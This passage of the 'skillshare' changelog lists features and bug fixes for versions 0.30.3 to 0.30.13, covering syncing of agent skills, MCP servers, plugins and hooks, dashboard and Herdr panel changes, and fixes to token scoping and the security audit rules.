- **Native Antigravity plugins are found and installed** — `plugin add --target antigravity-cli` installed the Claude build of a plugin and ignored native manifests. Skillshare now reads `.antigravity-plugin/plugin.json` and `.gemini-plugin/plugin.json` before the root `plugin.json`, and reads `.antigravity-plugin/marketplace.json` as the only catalog for the `antigravity` and `antigravity-cli` targets when it exists, falling back to `.claude-plugin/marketplace.json` when it does not. See [`plugin`](https://skillshare.runkids.cc/docs/reference/commands/plugin). Thanks to @jskswamy. Refs: #996, #997.
- **Assigning targets in the dashboard no longer rewrites a skill's header** — setting a skill's or agent's targets rewrote its whole frontmatter. In a file with Windows (CRLF) line endings, readers then lost the skill's name, description and metadata; in other files, a value such as `012` became `10` and a date gained a time. The dashboard now changes only the targets entry and keeps line endings, key order, comments and every other value as written. When it cannot make the change safely, it leaves the file alone and says why. Thanks to @salmonumbrella. Refs: #973.
- **Toggling manual invocation in `list` keeps flow-style frontmatter valid** — pressing `m` on a skill whose frontmatter is a single `{...}` mapping added `disable-model-invocation: true` on its own line after the mapping, where it had no effect and could make the header invalid. The flag is now set inside the mapping, and toggling it off again restores the original text. Thanks to @salmonumbrella. Refs: #970.
- **The skill editor keeps large integers exact** — saving a skill or agent after changing any field rounded integers too large for JavaScript, such as `9007199254740993` in `metadata`, even when you had not touched them. Unchanged values are now saved exactly as written; the form can still display them rounded. Thanks to @salmonumbrella. Refs: #971.
- **The skill editor no longer flattens lists of records** — a `metadata` list that holds mappings or nested lists, such as `metadata.sources`, showed as an empty text field, and typing in it replaced the records with plain strings. Such values now open in the read-only JSON view and survive edits to other fields. Lists of plain values, such as `metadata.targets`, stay editable. Thanks to @salmonumbrella. Refs: #969.
- **The desktop app can keep the dashboard language** — in the Skillshare desktop app, a language picked in the dashboard was forgotten on relaunch, because the app's web view does not keep the dashboard's storage, so it reopened in the system language. The dashboard now tells the app which language you picked and accepts it back when the app reopens it. This needs the next Skillshare App release as well. Thanks to @AlexisSerneels. Refs: #981, #982.

## [0.30.13] - 2026-11-21

### New Features

- **Extras in the Herdr panel** — the panel showed skills, agents, MCP servers, plugins and hooks, but not extras, which `sync --all` also syncs, so Overview could say *Everything is in sync* while an extra still waited for one. Extras are now listed with the other kinds: Overview counts them and the Sync button covers an extra that waits for a sync, and Library has an Extras tab with file extras and folder extras grouped by sync state. A preview shows the file, or a folder's files, and each target's mode and status. An extra whose source is missing is listed under **Need a look** with "source missing", since a sync cannot fix it. Memory notes are listed on their own under **Memory notes**, without a sync state, and are not counted twice. Nothing new can be changed from the panel. See [Using skillshare in Herdr](https://skillshare.runkids.cc/docs/learn/with-herdr). Thanks to @eirikc for the request and for building it. Refs: #930, #961, #972.
- **Check only the selected skills on the Updates tab** — a skill whose remote did not answer showed "Check failed", and the only way to check it again was to check everything once more. Ticking rows on the Skills tab of **Updates** now offers **Check N selected**, which checks only those skills and tracked repositories; every other row keeps its last result. See [`ui`](https://skillshare.runkids.cc/docs/reference/commands/ui). Thanks to @chung1912 for the request. Refs: #963, #965.

### Bug Fixes

- **Updating an agent from the dashboard keeps your local edits** — the update replaced an agent's file with the remote version even when you had edited it since install. An edited agent is now skipped like an edited skill: the Updates tab offers **Force Retry**, and the agent's own page asks before overwriting. An edited agent that is already at the remote version still shows as up to date, and assigning targets to an agent from the dashboard no longer counts as a local edit. Refs: #967.
- **Check works on the Agents tab of Updates** — pressing **Check for updates** on the Agents tab marked every agent "Check failed", because the check looked only at skills. Agents are now checked the way `skillshare check agents` checks them, and a locally edited agent can show **Modified locally**. Checking skills no longer overwrites the status of an agent with the same name or repository folder. Refs: #966.

## [0.30.12] - 2026-11-18

### New Features

- **Register every Git checkout in a workspace with `--scan`** — some tools, such as Codex, look for project skills only up to the Git root of the folder you open, so skills synced to a workspace folder were not seen inside the checkouts and worktrees it holds. `skillshare project add <root> --scan DIR` now registers the root and each Git checkout found below the scan folders as ordinary project entries with the same settings, in one write. It only adds: a checkout already registered with the same settings is kept, and one with different settings, its own `.skillshare/`, or a name that is already used is skipped with the reason, so it is safe to rerun after a new clone. On a name clash the name comes from the path (`.worktrees/app-a` → `worktrees-app-a`) and is saved. A scan folder that is missing or cannot be read is skipped with a warning. In the dashboard, **Add project** has **Also add each checkout inside this folder**, and **Review** lists each folder as Added, Kept or Skipped before anything is written. See [`project`](https://skillshare.runkids.cc/docs/reference/commands/project#scan). Thanks to @amphetamlne for the request. Refs: #953, #958.
  ```bash
  skillshare project add ~/work/suite --scan . --scan .worktrees \
    --target codex --skills-include 'team-*' --dry-run
  ```

### Bug Fixes

- **Removing a project says where its MCP and hook settings went** — a removed project's `mcp.projects` and `hooks.projects` entries stay on purpose, but the CLI only warned that `mcp.projects` still contained the root, with no next step. The warning now names the settings and where to remove them, and the dashboard's remove dialog says they stay and that removing the leftover row deletes them. Refs: #955.
- **MCP server rows show each Agent once** — rows drew the same Agent logos twice, in the count button and as chips under the name. Only the count button remains; opening it shows the toggles with each Agent's name. Target pickers on MCP and plugin rows fold open and closed and stay still under reduced motion, and a project's MCP **Targets** reads like the global defaults, with **Back to global** behind a confirm. Refs: #952.
- **Removing an OMP plugin no longer fails its own preview** — with other OMP plugins registered, apply could reject the removal with "plugin state changed since preview", because their package files were read in a different order each time. Refs: #949.

## [0.30.11] - 2026-11-17

### New Features

- **Share npm Pi packages from the dashboard** — **Share** on the Plugins page listed only the plugins added from an HTTPS Git source, so a Pi setup made of npm packages could not be passed on. The dialog now lists the Pi packages that Pi installed from npm after the plugins, under their own heading, and adds them to the copied command. Pi downloads an npm package itself, so each add names the built-in `pi` target and installs the package right away. With **Ask where to install each one** ticked, the command leaves out `--target pi` and `--no-tui` and asks which Pi targets to use. Plugins come first in the copied line, so a machine without Pi still adds every plugin before the first Pi package stops it. Pi packages from Git or a local path are not listed. See [Manage plugins across tools](https://skillshare.runkids.cc/docs/how-to/daily-tasks/sharing-plugins). Refs: #947.
  ```bash
  skillshare plugin add npm:pi-subagents --target pi -g --no-tui
  ```
- **Edit and remove Antigravity and Copilot hooks without importing them** — the dashboard's **Hooks in targets** dialog could change or remove a hook in place only for Agents that keep hooks as events of one settings file (Claude, Codex, Gemini, Cursor, Qwen, Droid). Antigravity and Copilot hooks had to be imported first. An Antigravity edit now replaces or removes the whole named block, and a disabled block stays disabled. A Copilot edit rewrites only the file's `hooks` key, and removing the hook deletes its file; Copilot rows show the file name, and the dialog says when a file will be deleted. Both keep the preview diff, the check that the file has not changed since it was read, and the backup, and the hook stays unmanaged. Hooks that are code (Pi, Oh My Pi, Amp, OpenCode) still need importing. Refs: #948.

### Bug Fixes

- **The dashboard page keeps its width when the scrollbar comes and goes** — whenever a page stopped needing to scroll (a short tab, a filtered list) or a dialog opened, the scrollbar vanished and the whole page grew 8px wider, then shrank again. The page now uses the system scrollbar, which takes no width where scrollbars overlay the content; on macOS it hides when idle. Scrolling areas inside the page keep the styled scrollbar. Refs: #945.
- **Custom targets appear in "Available in..." and "Set targets"** — the skill target menus listed only the built-in tools, so a target with a custom name could not be picked from the dashboard, and the order changed between openings. The menus now list the configured targets, sorted by name. Refs: #945.

## [0.30.10] - 2026-11-17

### New Features

- **Trust the Codex hooks skillshare writes** — Codex runs a user-level hook only after it is trusted, and only `/hooks` in its TUI recorded that. Every hook skillshare added or moved started untrusted, and `codex exec` skipped it without a word. `skillshare hooks sync --trust -g` now asks Codex which of skillshare's hooks are new or changed, in every Codex home it manages (account homes such as `codex-2` included), lists them with their full commands and records trust once you confirm. `--yes` (`-y`) skips the question for scripts; without a terminal and without `--yes`, nothing is trusted and the command fails. `--json` never asks, and reports each hook in a `codexTrust` list as `trusted`, `unchanged` or `needed`. Only `trusted_hash` in `config.toml` changes: a hook that is disabled in Codex is reported, not switched on, and hooks skillshare does not own are never touched. A home Codex cannot list is named in the error while the other homes are still trusted. In the dashboard, the Hooks page has a **Trust Codex hooks** button in global scope once nothing is waiting to be synced; its dialog shows each command and records trust only after you confirm. Global mode only, and `codex` must be on `PATH`; project-level and plugin hooks are not covered. See [`hooks`](https://skillshare.runkids.cc/docs/reference/commands/hooks#codex-trust). Thanks to @salmonumbrella for the request and the implementation. Refs: #828, #829.
  ```bash
  skillshare hooks sync --trust -g          # lists the commands, asks once
  skillshare hooks sync --trust --yes -g    # no question, for scripts
  ```

### Bug Fixes

- **`sync` and `init` leave alone what skillshare did not create** — on Windows, `init` followed by `sync` deleted entries in a tool's skills folder that skillshare never made, with no backup, and re-pointed another tool's junction. The manifest of what skillshare created now decides. Orphan cleanup keeps a folder whose name only looks like skillshare's flat naming (`team__shared`, `_drafts`) and a broken link that the manifest does not record, and warns about them. Merge sync re-points a same-name link only when skillshare made it or it already points into the source; otherwise the entry is reported as kept local. `sync --force` still removes or replaces these. During `init`, a folder identical to the source is moved to the trash under `replaced-by-init/` instead of being deleted. `doctor` reports such entries as kept, and a broken link that `sync` will remove as broken. Thanks to @endgame302 for the report and the fix. Refs: #914.
- **`diff` lists what `sync` removes** — the agent diff, in the CLI and the dashboard, listed every link no agent maps to as a removal, although agent sync prunes a link only in merge mode and only when it is broken or points into the source; a live link to another location was listed forever. The CLI diff also listed no orphan links for merge-mode skills, so a skill removed from the source showed nothing until `sync` pruned its link. Both now list exactly the links `sync` removes. Refs: #939, #940, #942.
- **`init` names the agent files it kept** — when a tool already had a file under an agent's name, the first sync kept it and `init` still said "Synced", while the tool went on loading its own file. `init` now prints a line per tool that names the kept files and the command that replaces them (`skillshare sync agents --force`). In symlink mode it says the whole agents folder was kept. Refs: #938, #943.
- **`sync agents --force` takes over an agent file that already matches** — where agents are copied instead of linked (Windows without Developer Mode), a file a tool already had with the same content as the source was kept and never tracked, even with `--force`, so later changes to the source did not reach it. With `--force` the file is now recorded as skillshare's and later syncs update it. Without `--force` nothing changes. Refs: #944.
- **Updating skills from the dashboard fetches each repository once** — the Updates tab cloned the repository once per skill and reinstalled every one, so 31 skills from 8 repositories took over a minute where `skillshare update --all` takes 16 seconds, and unchanged skills were reported as updated. Skills are now grouped by repository and branch, as the CLI does, and a skill that already matches upstream is shown and counted as up to date. Refs: #931.
- **One progress indicator while an update runs** — an update showed a spinner in the status card, a progress bar, a spinner on the active row and a moving line under it at once, and the bar disappeared before it reached the end. There is now one bar that shows work before the first item finishes and completes before it fades; the active row is marked by a light sweep over its status text. Backup, install from config, the plugin update dialog and pending Doctor checks follow the same rule. Refs: #932.
- **The hooks dialog for targets opens with nothing selected** — the dialog where a hook is edited or removed in its target file opened with every hook ticked, so removing one could import the rest by accident. It now opens with nothing selected, and its entry points are named **Hooks in targets** and **Not managed yet** instead of "Import". The review step lists each hook once, shows a count per action on each file and opens a diff on request. When the OpenCode CLI is missing, the dashboard says the command was not found and what to do, instead of showing the raw error. Refs: #935.

## [0.30.9] - 2026-11-16

### New Features

- **Edit and remove unmanaged hooks from the import dialog** — the dashboard's hooks import dialog listed every Agent's hooks in one long scroll of full commands, and a hook could not be changed without first handing it to skillshare. The dialog now shows one Agent at a time from a rail, with short rows that open to the full commands. A hook that lives as an event in an Agent's settings file can be edited or removed in place: the change stays pending, a review step shows the file diff, and only then is the file written, with a backup that restores it. The hook stays unmanaged. Whole-file hooks, Copilot files and Antigravity blocks still have to be imported first. Refs: #920.

### Bug Fixes

- **OpenCode v2 hooks and plugins keep their directory packages** — OpenCode v2 loads a plugin as a directory package, not a flat file. On v2, a synced hook is now written as `plugins/skillshare-NAME/index.ts` plus `package.json` and registered in `opencode.json(c)`; v1 keeps the flat `skillshare-NAME.ts`. A hook can carry a complete package with `bindings.opencode.package`, a map of relative filenames to contents whose manifest and dependency requirements are kept as written, and `hooks import --from opencode` reads package directories under the native `plugins` folder. When `opencode --version` cannot be detected, only the OpenCode bindings are skipped with a warning and every other Agent syncs normally. Skillshare never runs plugin code or installs dependencies. See [`hooks`](https://skillshare.runkids.cc/docs/reference/commands/hooks#opencode-v2-directory-packages). Thanks to @salmonumbrella for the report and the fix. Refs: #913, #915.
- **`prompt-injection-1` no longer flags typed variables and docstrings** — the rule reported ordinary source lines such as `root: Path = Path(".")` or a docstring entry `root: Repository root containing the manifests.` as CRITICAL prompt overrides. In source files (`.py`, `.js`, `.ts`, `.go`, `.rs`, `.sh` and similar, plus `Makefile` and `Dockerfile`), the built-in rule now matches only uppercase labels such as `ROOT:`. The file extension decides, so a text file cannot switch the check off. Markdown, text and configuration files, and code fences in Markdown, keep the case-insensitive match, and a custom regex under the same ID is used as written. A lowercase `system: "..."` in a source file is no longer reported by this rule. Thanks to @maciejniec for the report. Refs: #921, #923.
- **SARIF reports each rule's highest severity** — when one rule produced findings of different severities, such as a HIGH match in a comment before a CRITICAL match in code, the rule's descriptor in `audit --format sarif` kept the first one's level and `security-severity` score. It now carries the highest; each result keeps its own level. Thanks to @salmonumbrella for the fix. Refs: #916.
- **MCP conflict resolution no longer loops between Agents** — when Agents held different definitions of one server, importing one Agent's version was refused with "unresolved conflicts prevented adoption" because another Agent's conflict blocked it, yet the source was saved, so importing from the other Agent flipped it back. Adoption now depends only on the conflicts of the entries being resolved, in the dashboard and in the interactive `mcp import`. **Replace with source** settles every conflict of that server at once, and after a conflict import a hint names the Agents that still need it. Refs: #919.
- **The Herdr panel works on Windows** — every panel action ran `sh`, which a default Git for Windows install does not put on `PATH`, so Herdr reported that `sh` was not found. With a working `sh`, each job then waited out its 15-minute limit, because its result folder was printed as a path Herdr could not open. The panel now falls back to Git for Windows' `bin/sh.exe` and reports job folders as `C:/...` paths. Use **Update panel** in the panel's header to get the new version. Thanks to @jani-nieminen-framehaus for the report. Refs: #922, #924.
- **`skillshare --help` describes the Git and CLI commands** — the Git and CLI groups listed their commands on one line with no summaries. `commit`, `push`, `pull`, `upgrade`, `updates`, `hub`, `tui`, `completion` and `version` now each have a row and a summary, like every other group.
- **The dashboard agrees with itself about where a skill goes** — a target with skills switched off appeared on the skill page as "Symlink mode, filters do not apply" with its switch on, and counted toward the total. It now reads **Skills off**. The Skills list left symlink-mode targets out of the Targets column and the target filter, although every skill is live there; it now counts them, as the skill page and the Sync page do. The **All** option under **Set targets**, which clears a skill's own `targets:` field, read as "synced to every target"; it is now **No limit**, and the toast says the skill is no longer limited to a target. Thanks to @druellan for the report. Refs: #925, #926, #927, #928, #929.

## [0.30.8] - 2026-11-15

### New Features

- **MCP clients can browse skill folders** — `skillshare mcp serve` now implements the optional directory part of the MCP Skills extension. The server advertises `directoryRead: true`, and `resources/directory/read` with a URI such as `skill://_team/tools/pdf` lists that folder's direct entries, including empty folders as `inode/directory`. A file or an unknown folder returns `-32602`. `resources/list` now lists each served `SKILL.md` with the name and description from its frontmatter. Both lists are sorted by URI and return up to 100 entries per page, continued with `nextCursor`. Thanks to @salmonumbrella for the report and the implementation. Refs: #895, #905.
  ```json
  {"jsonrpc": "2.0", "id": 1, "method": "resources/directory/read", "params": {"uri": "skill://_team/tools/pdf"}}
  ```
  Frontmatter returned by the server now follows YAML 1.2 rules, the way clients read the file themselves: `updated: 2026-11-14` stays the text `"2026-11-14"` instead of becoming a timestamp, and `012` is 12 instead of octal 10. A skill with such a date under `metadata` is no longer left out of the Executor index at `/.well-known/agent-skills/`.

### Bug Fixes

- **Tracked repositories this machine has not cloned keep their records** — `pull` brings tracked repository records but not their checkouts, which are git-ignored. On a machine without the checkout, the next `install` dropped the record and its audit acceptances, and the next `push` removed the repository on every machine. Global reconcile now keeps those records. `skillshare install -g` restores missing checkouts, and `skillshare uninstall _team -g` drops one instead: it removes only the record and its acceptances, nothing goes to trash, and `uninstall --json` lists it under `record_only`. In global mode, `unlink` also forgets the record kept for that link name. `status`, `check`, `update` and `doctor` suggest both options. In the dashboard, such a repository shows **No checkout on this machine**, and **Uninstall** removes only its record. Thanks to @ndeybach for the request and @salmonumbrella for the fix. Refs: #823, #880.
- **Uninstalling a tracked repository keeps repositories installed into its group** — with `_team` checked out and `team/_b` (installed with `--into team`) not cloned on this machine, `uninstall _team -g` also removed `team/_b`'s record and audit acceptances. Since reconcile keeps such records but cannot recreate them, the next `push` lost `team/_b` on every machine. Refs: #898, #900.
- **Fields under `metadata` no longer stand in for the skill's own** — some readers scanned `SKILL.md` line by line and took a `name`, `description` or `tags` written under `metadata:` as the skill's own, so a nested value could appear in search results, audit findings or the hub index. They now read only top-level fields; custom data under `metadata` is kept as it is. `hub index` and `hub draft` now read tags the same way, and both accept `tags: git, workflow` and YAML lists such as `tags: [git, workflow]`. Thanks to @salmonumbrella for the report and the fix. Refs: #894, #901, #909.
- **The Doctor page names the check that is still running** — a slow check, such as the plugin check that asks each agent's CLI what is installed, held back every check after it behind an unlabeled placeholder. The plugin check, the skill source scan and the Git status check now show as a row with their name and **Checking** while the later checks finish, and the result replaces the row. `GET /api/doctor/stream` sends these as `pending` rows. CLI output is unchanged. Refs: #870, #889.
- **The desktop app can start the dashboard in your theme** — the desktop app passed its theme in one `?theme=` value, which cannot say Dark + Clean or Playful dark. On Linux, where the embedded page's storage is not kept between launches, the dashboard started in another theme and reported it back as if you had picked it. The dashboard now accepts `?mode=dark|light` and `?style=clean|playful`, which win over `?theme=`, and tells the embedding app when a page starts, so it can tell a starting theme from your choice. This needs the matching desktop app update. Refs: runkids/skillshare-app#128.

## [0.30.7] - 2026-11-13

### New Features

- **Let accepted findings pass `skillshare audit`** — findings you accept with `--force` during `install` or `update` are recorded, but `skillshare audit` kept failing on them, so a skill installed that way failed every CI audit. `audit --respect-accepted` applies those acceptances the way the update gate does: the findings stay in the report, marked as accepted, but no longer count toward the exit code. A changed finding needs a new acceptance, and without the flag `audit` behaves as before. JSON marks them `"acknowledged": true` and counts them in `summary.accepted`, Markdown adds `(accepted earlier)`, and SARIF lists them as external suppressions. The dashboard always applies acceptances: the Audit page mutes accepted findings, counts them separately and shows them with **Show accepted**. Acceptances recorded for a tracked repository now also apply to the skills inside it, in `audit` and in the install, update and edit gates, except bundled hook and settings findings. Thanks to @vieGPT for the report. Refs: #869, #872.
  ```bash
  skillshare audit --respect-accepted
  skillshare audit --respect-accepted --threshold high --format json
  ```

### Bug Fixes

- **Source credentials stay out of the operation log** — `install` logged the source exactly as typed, so a URL such as `https://user:token@host/repo.git` put the token in `operations.log`. Sources are now logged without user info, query or fragment, including where a message repeats them. Thanks to @salmonumbrella for the report. Refs: #878, #881.
- **A broken `audit-rules.yaml` no longer turns the audit off** — when the global `audit-rules.yaml` did not parse or one of its patterns did not compile, global scans dropped the error and ran without any pattern rules, so audits silently reported fewer findings. Every scan that uses the rules now reports a scan error that names the file. An install whose audit cannot run is blocked and what it installed is removed, for skills, agents and tracked repositories; `--force` does not override this, and `--skip-audit` still skips scanning. `update` and `upgrade --skill` keep the installed copy, and `update --all` lists the item under "Blocked by security audit" and exits non-zero. Thanks to @salmonumbrella for the report. Refs: #879, #882.
- **`install --json` no longer overwrites without `--force`** — `--json` also turned on `--force`, so a script that only wanted JSON output replaced locally edited skills and agents. JSON now changes only the output: existing items are kept and listed in a new `skipped` array, and overwriting needs `--force`. `install -p --json` no longer follows a changed lock pin unless `--force` or `--update` is given. Thanks to @salmonumbrella for the report and the fix. Refs: #877, #884.
- **Reinstalling from the same repo is reported as skipped** — the docs say a reinstall from the same repository is skipped with a warning, but the check read only the per-skill file that installs no longer write, so the reinstall failed with "already exists". It now reads `.metadata.json`: reinstalling the same skill of a repo without `--force` exits 0 and lists it under `skipped`. Another skill of that repo that would take the same folder, for example through `--name`, is still a conflict. Reinstalling a single-skill repo with `-s <skill> -a <agent>` still installs the requested agent. In the dashboard, batch installs report kept skills and agents as skipped instead of installed, the install dialog says they are already installed, and a tracked reinstall of the same repo returns 409 instead of an error. The Herdr panel reports skipped names the way it reports failed ones. Refs: #887.
- **`skillshare log` shows what an install skipped** — install entries now record skipped skills and agents, shown as `skipped=` in `skillshare log`. This covers CLI installs, `skillshare search` installs, and installs from the dashboard, including config installs. Refs: #886, #887.
- **OMP plugins installed into a registered marketplace update again** — installing an Oh My Pi plugin from a marketplace that was already registered used OMP's cached catalog, so OMP recorded an older version and every later update was blocked, while `plugin update --all` skipped it and exited 0. Install now refreshes the marketplace catalog first, and removal follows the version OMP actually recorded once its scope and cache path check out. A target that cannot update is now reported as failed: the other targets still update, `--dry-run` shows the failed rows and exits non-zero, and the plan JSON marks it `failed: true`. Thanks to @salmonumbrella for the report and the fix. Refs: #851, #853.
- **Imported plugins no longer fail `plugin update --all`** — the native-support check ran before the rules that intentionally skip a plugin, so an imported Grok plugin made every `plugin update --all` exit non-zero. Intentional skips now stay skips and point to the native client; changes that run a native command are still checked. Refs: #873.
- **The Doctor page shows checks as they finish** — the dashboard's Doctor page waited for every check, up to about 30 seconds when a plugin CLI did not answer, and the request was sometimes cut off. Checks now appear as each one finishes, and **Run again** keeps the previous result until the new one is done. The audit, diff and doctor views show the server's reason when a stream fails. API clients can use the new `GET /api/doctor/stream`. Refs: #870.

## [0.30.6] - 2026-11-11

### New Features

- **Fail CI when something is not up to date** — `skillshare check --exit-code` exits with code `1` when a check ran cleanly but finds an available update, a stale or locally modified skill, or a tracked repository that is behind, has uncommitted changes or is missing. Without the flag, `check` still fails only when an item could not be checked. Items with nothing to compare (status `local`) are left out. It works with `--json` and `check agents`, and cannot be combined with `--diff`. Refs: #865.
  ```bash
  skillshare check --all --exit-code          # Skills and agents in one CI step
  skillshare check --exit-code --json > check.json
  ```
- **Herdr panel as a standalone mod** — the panel now also ships as a Mod package that adds only the skillshare toggle and panel to your current Herdr layout, keeping your status bar, usage meters, theme and other customizations. The complete layout is still available, and the update instructions for both now tell your agent to replace only the installed skillshare mod. See [Herdr](https://skillshare.runkids.cc/docs/learn/with-herdr). Refs: #857.
- **Update check results in the Settings version row** — in Web **Settings → General → Updates**, the row now shows the installed CLI and skill versions, the result of a manual check with its time, and the next action (**Update now**, **Check again** or **Retry**) together, instead of a separate note below the card. Refs: #849.

### Bug Fixes

- **Provider tokens go only to their own hosts** — `GITHUB_TOKEN`, `GITLAB_TOKEN`, `BITBUCKET_TOKEN`, `AZURE_DEVOPS_TOKEN`, `GITEA_TOKEN` and `CNB_TOKEN` are now sent only over HTTPS on the default port (or 443) to `github.com`, `gitlab.com`, `bitbucket.org`, `dev.azure.com`, `*.visualstudio.com`, `gitea.com` and `cnb.cool`. A host whose name merely contains a provider name no longer receives that provider's token. GitHub API credentials stay on `api.github.com` and `raw.githubusercontent.com` and are dropped on cross-origin redirects. The web dashboard's remote search and install preview now refuse cross-site browser requests, as its other actions already did. Refs: #861.

  **If you install from a self-hosted server**: add a self-hosted Gitea or CNB server's exact hostname to `gitea_hosts` or `cnb_hosts`, even when the name contains `gitea`. For GitHub Enterprise, self-hosted GitLab and other hosts, use a host-scoped Git credential helper, or set `SKILLSHARE_GIT_TOKEN` only for that command, since it is sent to any HTTPS source.
- **Linked folders cannot redirect agent installs** — a repository's `.agents/skills/` fallback is used only when `.agents` and `skills` are real folders, not symlinks or junctions, even with `follow_source_links: true`. Installing or updating discovered agents refuses a destination reached through a link, and an audit that blocks the update leaves the existing agent files unchanged. Refs: #861.
- **`check --all` checks agents too** — `check --all` ran only the skills check, so `check --all --exit-code` passed while an agent had drifted. It now prints a Skills and an Agents section, and `--json` adds an `agents` array beside `tracked_repos` and `skills`. `--all` is now rejected together with names or `--group` instead of being ignored. Refs: #867.
- **`check --json` stays valid JSON** — `check <name> --json` printed warnings before the JSON, and when no name or group matched it printed an empty result and exited 0, so a mistyped name passed a CI gate. With `--json`, a run where nothing matches now exits 1 with an `{"error": "..."}` object, skipped names go in a `warnings` array, and other failures such as an invalid flag combination use the same error object. Refs: #868.
- **Project `config.yaml` matches what is installed** — in project mode, `uninstall -p` and removing a skill or tracked repository in the dashboard left its entry in `.skillshare/config.yaml`, so the next `install -p` brought it back; they now remove the entry and its lock pin. Reinstalling a skill from another source or branch updated only local records, so teammates kept installing the old source; the config entry now follows. On a fresh clone, `install <source> -p` no longer deletes the other declared skills that are not installed yet. Thanks to @ErykJakubik for the report. Refs: #858, #860.
- **Skills installed with `-s` from GitLab, Bitbucket or `file://` install again** — `install <repo> -s <skill>` recorded a source that these hosts parsed as a different repository, so `install -p` on a fresh clone tried to clone one that does not exist. New installs record a source every host can install from, and the dashboard still marks those skills as installed. Skills recorded the old way are repaired on their next `update`, `install <name> --update` or dashboard update, and in project mode the `config.yaml` entry follows unless a teammate changed it. `hub draft` and `hub index` now publish the installable source. Refs: #859, #862, #863, #866.
- **Running skillshare from a Git hook no longer touches the hook's repository** — Git exports `GIT_DIR`, `GIT_WORK_TREE` and related variables to hooks in a linked worktree, and skillshare's own Git commands inherited them. From a `post-checkout` or `post-merge` hook, an install could turn on sparse checkout in your repository (a later merge then removed files outside the skill's path), and `push` could commit into it. skillshare's Git commands now ignore those variables; `GIT_CONFIG_COUNT` and `GIT_CONFIG_PARAMETERS` still apply. Thanks to @tomerzcod7 for the report. Refs: #852, #854.
- **The Herdr panel shows results as they load** — a slow plugin inventory no longer holds up the whole panel. Each list appears when its read finishes, and rows that needed attention stay visible as unconfirmed while a refresh is pending or has failed. Refs: #855.

## [0.30.5] - 2026-11-11

### New Features

- **Choose when Skillshare checks for new versions** — `skillshare updates off` stops automatic CLI and built-in skill version checks and their notifications, including cached notices, web update dialogs and version badges. In global mode, the switch under Web **Settings → General → Updates** saves the same preference. The global preference also applies to projects; the project-mode Web switch is read-only. Manual checks and upgrades remain available, and upstream checks for installed resource sources are unchanged. Automatic checks remain enabled by default. Thanks to @LloydPowell771 for explaining the monthly update workflow and requesting this option. Refs: #846, #847.
  ```bash
  skillshare updates off          # Disable automatic checks and notices
  skillshare updates check        # Explicitly check the CLI version now
  skillshare updates on           # Restore automatic checks
  ```
  The global `config.yaml` setting is `updates.auto_check: false`. `SKILLSHARE_AUTO_UPDATE_CHECK=false` overrides it for a process and its children without changing the saved preference.

## [0.30.4] - 2026-11-10

### New Features

#### Herdr panel

- **Overview and Library** — the panel now opens on **Overview**: one headline that says whether anything needs you, one **Sync** button, a map from the source to every target, and only the rows that need attention. **Library** holds the full lists, with its own Sync beside the filter. A row shows a name and one short state; clicking it opens a preview with its document, its targets and its details. MCP previews show the names of env, header and token entries, never their values. A machine with uncommitted or unpushed work offers a sync both ways, and warnings and errors clear after 8 seconds. Refs: #836.
- **Enable and disable from the panel** — the preview of a skill or an agent offers **Disable**, or **Enable** when it is off. The panel asks first, then runs `skillshare disable` or `skillshare enable` for that entry, and the next sync applies it. If another pattern in your ignore files still decides the other way, the panel says the entry did not change instead of reporting success. Refs: #843.
- **The panel updates itself** — the panel now carries the skillshare version it shipped with and, while shown, checks once an hour for a newer published release. When there is one, the header shows **Update panel**, which replaces the panel's folder with the one from that release and reloads it. The files it replaces are kept once in `.bak-update-<version>` inside the panel's folder. Refs: #839.
- **Results show at once** — disabling, enabling, uninstalling and changing a hook show their outcome as soon as you confirm, and a finished install lists its skills without waiting for the next read. An update or a sync can still be stopped by an audit or a failed target, so their rows say "updating…" or "syncing…" until skillshare answers. A failed operation puts the rows back. Refs: #844.
- **Targets behind a collapsed map line** — the Overview map draws at most six lines, so with more targets the last one reads "2 others" or "+3 more". Resting the pointer on it now lists those targets with their state. Refs: #842.

### Bug Fixes

- **A nested skill's references are checked against its own folder** — when `skillshare audit` scanned a parent skill, it resolved the links of a skill nested inside it against the parent. A valid `references/ok.md` in the nested skill was reported as a dangling link, and a `../SKILL.md` that leaves the nested skill was not reported as an escape, so auditing the parent disagreed with auditing the nested skill directly. Both now give the same findings, and `doctor` reports each finding once instead of once for the nested skill and again for its parent. Thanks to @salmonumbrella for the report. Refs: #834, #845.
- **OMP and Pi plugins update without uninstalling first** — `skillshare plugin update` blocked every Oh My Pi plugin, so moving one to a new commit meant uninstalling it. An update now removes Skillshare's own installation and installs the new version, and one `plugin update --all` can refresh several OMP plugins. Pi plugins were blocked whenever the catalog name differed from the name in `package.json`, for example after an upstream npm rename; that check is gone. When a plugin is installed on several Agents and one of them cannot update, the others still update, each failure is listed with its reason, and the command exits non-zero. Thanks to @salmonumbrella for the report. Refs: #833, #837.
- **`install --json` and `uninstall --json` say why they failed** — a failed `install --json` printed empty `skills` and `failed` lists with exit code 1 and no reason. The JSON now has an `error` field, in global and project mode. `uninstall --json` has the same field with each failed name and its reason, and `uninstall -p --json` now prints only JSON instead of text and a prompt. An install from one source or from config in which every skill fails now exits non-zero and names each skill and reason; if some skills install or are skipped, it still exits 0. Refs: #831, #835.
- **The Herdr panel offers the skills the CLI would install** — installing from a repository URL in the panel listed every folder with a `SKILL.md`, including copies under `.claude/skills/` that `skillshare install` skips, so picking one could end as a success with nothing installed or install a different skill of the same name. The panel now asks the CLI for its plan, and a failed install is shown as a failure. For your own scripts, `install --dry-run --json` returns the same plan in a `planned` list of names and paths. Thanks to @andrenagusch for the report. Refs: #838, #841.
  ```bash
  skillshare install owner/repo --dry-run --json
  ```
- **The Herdr panel's header no longer overlaps** — with **Update panel** showing, the button was drawn over the folder and machine label. The label now shortens with an ellipsis. Refs: #840.
- **Rows no longer show through the dashboard toolbar's lower edge** — in the Clean style, list rows were visible through the bottom edge of the toolbar that sticks while you scroll. The toolbar now keeps its blur across its full height. Refs: #830.

## [0.30.3] - 2026-11-10

### New Features

- **Hermes Agent as an MCP target** — `skillshare mcp` can now sync servers to Hermes Agent and import them from it. Skillshare writes named entries under `mcp_servers` in `~/.hermes/config.yaml` and keeps the file's other settings, comments and the servers it does not manage. Stdio and Streamable HTTP servers and environment references are supported; set `options.hermes.auth: oauth` to use Hermes's own OAuth login, which Hermes keeps managing. An absolute `HERMES_HOME` selects another profile. Hermes is global only, and SSE servers are refused on import. Thanks to @LloydPowell771 for the request. Refs: #825, #826.
  ```bash
  skillshare mcp import docs --from hermes --target claude --target codex --sync
  ```
